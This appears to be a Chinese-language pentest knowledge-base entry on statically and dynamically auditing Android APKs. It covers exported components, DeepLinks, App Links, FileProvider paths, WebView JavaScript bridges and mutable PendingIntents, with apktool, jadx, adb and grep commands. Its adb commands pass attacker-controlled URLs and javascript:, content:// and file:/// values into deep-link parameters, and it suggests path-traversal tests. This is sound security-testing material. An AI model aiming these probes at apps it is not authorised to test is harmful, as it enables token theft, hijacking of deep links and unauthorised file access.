---
id: android-apk-unpack-and-manifest-audit
title: "APK 解包与 Manifest 导出组件、DeepLink、FileProvider 审计"
category: 07-Mobile
subcategory: android-static
granularity: payload
summary: "解包 APK，定位导出组件、DeepLink、FileProvider 与 WebView 入口的攻击面。"
prerequisites:
  - "JDK 17+、apktool 2.9+、jadx 1.4+；样本为本地授权 APK，含所有 split"
  - "运行时复核使用 Android 7.0+ 测试机；多应用越权验证需安装普通 UID 探针 APK"
  - "adb shell 仅用于枚举，不能代替第三方应用验证 ContentProvider 权限"
reliability: medium
tags: [android, apktool, jadx, "android:exported", android-exported, deeplink, browsable, FileProvider, intent-filter, pendingintent, WebView, manifest-audit, apk-security]
sources:
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/mobile-pentesting/android-app-pentesting/android-applications-basics.md"
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/mobile-pentesting/android-app-pentesting/apk-decompilers.md"
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/mobile-pentesting/android-app-pentesting/webview-attacks.md"
---

## 精确特征 / 触发判据（版本差异矩阵、结构体偏移表、常量魔数、识别特征或前提条件）

| 检查面 | 精确判据 | 版本 / 边界 |
|---|---|---|
| APK 容器 | ZIP（`50 4b 03 04`）；`AndroidManifest.xml`、`resources.arsc`、`classes*.dex`、`lib/<abi>/` | split 的 manifest/组件可能不在 base.apk |
| 二进制 manifest | AXML chunk 通常以 `03 00 08 00` 开头（type=0x0003, headerSize=8） | 解包后再 grep，直接阅读二进制会漏项 |
| 组件导出 | `android:exported="true"`，或旧 targetSdk 下含 intent-filter 的隐式默认导出 | API 31 / Android 12+ 对含 filter 组件强制显式声明；最终以合并清单为准 |
| DeepLink | 目标组件 `exported` 且 filter 同时含 `VIEW`、`BROWSABLE`、`<data android:scheme=...>` | 自定义 scheme 无域名所有权；App Links 需 `autoVerify` 与 assetlinks |
| App Links | `http/https` + `autoVerify="true"`，运行态域名须为 verified | API 23+；验证失败会退回浏览器/选择器 |
| FileProvider | provider 为 `androidx.core.content.FileProvider` 或子类，`grantUriPermissions="true"`，meta-data 指向路径 XML | 常见 `exported="false"`；`root-path`、宽 `external-path` 扩大暴露范围 |
| 路径配置 | `files-path` / `cache-path` / `external-files-path` / `external-cache-path` / `root-path` | `file_paths.xml` 在 `res/xml/`；名字与 meta-data 资源一致 |
| WebView 入口 | activity 读取 Intent extra/query 后调 `loadUrl`、`loadData*`，或挂载 `addJavascriptInterface` | JS 默认关闭；桥一旦挂载对同一 WebView 的所有页面可见 |
| PendingIntent | `FLAG_MUTABLE` 包裹可被填充的隐式 Intent，未限制 component/action/data | API 31+ 须显式选 MUTABLE/IMMUTABLE；API 34+ 目标应用通常禁止可变隐式 PendingIntent |
| 调试 / 备份 | `android:debuggable="true"`；`allowBackup=true` 且备份规则过宽 | debuggable 可 JDWP 附加；备份策略还要看 `dataExtractionRules`（API 31+） |

- manifest 合并会引入依赖库组件。用 `apkanalyzer manifest print` 看最终二进制清单，再用 `dumpsys package` 看实际安装注册；源码里的 `<meta-data>` 名字也可能被构建期替换。
- 组件权限只写 `android:permission` 不等于安全：需确认 protectionLevel、调用方是否可自授权、provider 的读/写权限是否分开设置。
- 深链参数常在 `onCreate` 与 `onNewIntent` 两处消费；只搜索 `getQueryParameter("url")` 会漏掉 `getIntent().getData()`、`ClipData`、`getStringExtra`、`Uri.parse` 的二级入口。

## 核心原理与关键约束（只写决定成败的硬约束与绕过条件）

- **导出是跨应用可达的必要条件，不是充分条件。** `exported="false"` 组件仍可能被同包 PendingIntent、`grantUriPermission`、代理 Activity、动态广播或 `Intent` 嵌套重定向打到；必须沿 `startActivity/startService/sendBroadcast` 追到真实目标。
- **Intent filter 是匹配器，不是鉴权器。** 多个 filter 的同一组件会被外部显式指定；只检查 action/host 的 handler 仍可收到其余 extras、data scheme 与类型被替换的 Intent。优先找“读 extra 后直接 loadUrl / 拼路径 / 开文件”的汇。
- **自定义 scheme 天生可被抢注。** 普通应用声明同一 scheme 即可参与竞争；敏感回调把 `code`、token、reset secret 放进 URI 时，抢注者可直接收到。下一步验证浏览器触发、授权码是否 PKCE/state/应用绑定、是否可重放。
- **App Links 需验证运行态而非只读 manifest。** `pm get-app-links` 的非 verified 状态意味着可被浏览器或其他 handler 截获；检查 assetlinks 证书指纹、主机规范化、错误子域。Android 16 还引入严格 Intent 匹配（`intentMatchingFlags`），旧 PoC 失败先对照 API 35/36。
- **FileProvider 共享的是授权后的 URI，不是任意路径。** AndroidX FileProvider 会做根目录校验；风险来自 `exported=true`、读/写权限缺失、过宽路径根、以及对 `DISPLAY_NAME`/`getLastPathSegment` 未规范化的接收方。直接用红队应用请求 `content://authority/...`，并测试 `../` 与编码层级。
- **WebView 的安全边界取决于最终 URL。** 只要攻击者能让不可信页面进入已挂载 bridge 的 WebView，`addJavascriptInterface` 对象就可被直接调用；`setAllowFileAccess(false)` 不会限制桥内 Java 代码主动 `FileInputStream` 读文件。
- **extras 不携带可信来源。** 同包 sentinel extra、`getCallingActivity()` 返回值的“存在性”、`getReferrer()` 都不能证明调用者可信；必须绑定真实 UID/签名/授权。`adb shell` 拥有比普通 app 更多权限，其成功通常不等于跨应用可利用。

## 可直接改参的 Payload / 代码片段 / 命令（完整可改参的 C/Python/pwntools/Frida/GDB/HTTP 片段）

```bash
# 解包与双引擎对照：apktool 负责资源/manifest，jadx 负责 Java/Kotlin
apktool d -f app.apk -o apk_out
jadx -d jadx_out app.apk
apkanalyzer manifest print app.apk > manifest.xml
apksigner verify --print-certs app.apk
unzip -l app.apk | grep -E 'classes[0-9]*\.dex|AndroidManifest.xml|lib/.+\.so|res/xml/'
```

```bash
# 先拉取全部 split，再查安装路径；不要只分析 base.apk
PKG=com.example.app
adb shell pm path "$PKG"
adb shell dumpsys package "$PKG" > installed_pkg.txt
adb shell pm get-app-links "$PKG"
```

```python
# apktool 解码后的 AndroidManifest.xml 已展开 intent-filter；按真实合并清单审计
import sys, xml.etree.ElementTree as ET
A = "{http://schemas.android.com/apk/res/android}"
root = ET.parse(sys.argv[1]).getroot()
for tag in ("activity", "activity-alias", "service", "receiver", "provider"):
    for c in root.iter(tag):
        filters = c.findall("intent-filter")
        data = [d.attrib for f in filters for d in f.findall("data")]
        print(tag, c.get(A + "name"), "exported=", c.get(A + "exported"),
              "permission=", c.get(A + "permission"),
              "authorities=", c.get(A + "authorities"),
              "grantUri=", c.get(A + "grantUriPermissions"),
              "filters=", len(filters),
              "actions=", [a.get(A + "name") for f in filters for a in f.findall("action")],
              "data=", data)
```

```bash
# ADB 侧验证模板：先显式打目标组件，再用隐式 URL 复现真实入口
adb shell am start -W -n com.example.app/.EntryActivity
adb shell am start -W -a android.intent.action.VIEW \
  -d 'myscheme://trusted.example/web?url=https://attacker.example/poc.html'
adb shell am start -W -a android.intent.action.VIEW \
  -d 'https://trusted.example/path?next=https://attacker.example/'
# ContentProvider 只能用 adb 做低置信枚举；最后换普通应用 UID 复测
adb shell content query --uri content://com.example.app.exported/rows
adb shell content gettype --uri content://com.example.app.exported/rows
```

```bash
# 静态追踪：导出组件 -> Intent 转发 -> WebView / 文件读写 / 内部组件
cd jadx_out
rg -n 'getStringExtra|getData\(\)|getQueryParameter|loadUrl\(|loadData|addJavascriptInterface|startActivity|setClassName|setComponent|getLastPathSegment|DISPLAY_NAME|FileOutputStream|FileInputStream|openFileDescriptor|grantUriPermission' .
rg -n 'android:exported="true"|android:scheme=|BROWSABLE|autoVerify|grantUriPermissions|FILE_PROVIDER_PATHS' ../apk_out
```

- 对导出的 `support_url`/`url` 参数，分别打 `https://attacker.example/poc.html`、`javascript:...`、`content://com.attacker.app/...`、`file:///...`；同一组件只测一种 scheme 不足以证明不可利用。
- 验证 FileProvider 前先用 `aapt dump xmltree app.apk res/xml/file_paths.xml` 确认路径资源，再在探针应用里 `getContentResolver().openInputStream(uri)`；`SecurityException` 才是真正的跨应用结论。
- 需要 JDWP 调试时先确认 `android:debuggable=true`，再走 `adb jdwp`/调试器；可调试 APK 的额外日志和文件访问也应纳入审计范围。

## 失败模式与排障（列出最常见的 3~5 种翻车原因与直接修法）

| 翻车现象 | 直接原因 | 修法 |
|---|---|---|
| apktool/JADX 解码失败，组件看起来只有几个 | 运行了加固壳 DEX，或缺失 split/compat 资源；样本 ZIP 元数据被畸形化 | 先跑 `apkid`，查 `Application` 真实实现与 `attachBaseContext`；用 `apkanalyzer`/最新 apktool；只对隔离副本做修复，保留原件哈希 |
| `am start -d myscheme://...` 只弹选择器或进浏览器 | 自定义 scheme 被多个应用注册，或 App Links 验证失败 | 用 `-n` 指定组件确认 handler 可达；`pm get-app-links` 检查 verified；补安装正确 split，测 API 35/36 的匹配差异 |
| 静态看到 `exported=false` 就判安全，运行时却被打开 | 代理组件、PendingIntent、动态 broadcast 或 URI 授权能绕过 | 从所有入口向 `setClassName`、`startActivity`、`startService` 反向搜索；测试同包代理与嵌套 Intent；以实际 app UID 行为为准 |
| `content query` 成功但 PoC 应用被拒 | shell UID 权限高于普通第三方应用，或 provider 是 signature 权限 | 写最小输入法/普通 Activity 探针，把 `adb` 包换成探针包；检查 provider 的读/写权限与 `targetSdkVersion` |
| FileProvider URI 报 `IllegalArgumentException`/403 | URI 不在 `file_paths.xml` 允许根内，或 `exported`/grant 权限不匹配 | 核对 authority、路径元素、`grantUriPermissions`；让发送方用 `FLAG_GRANT_READ_URI_PERMISSION`；不要直接拼绝对路径绕过 FileProvider 校验 |
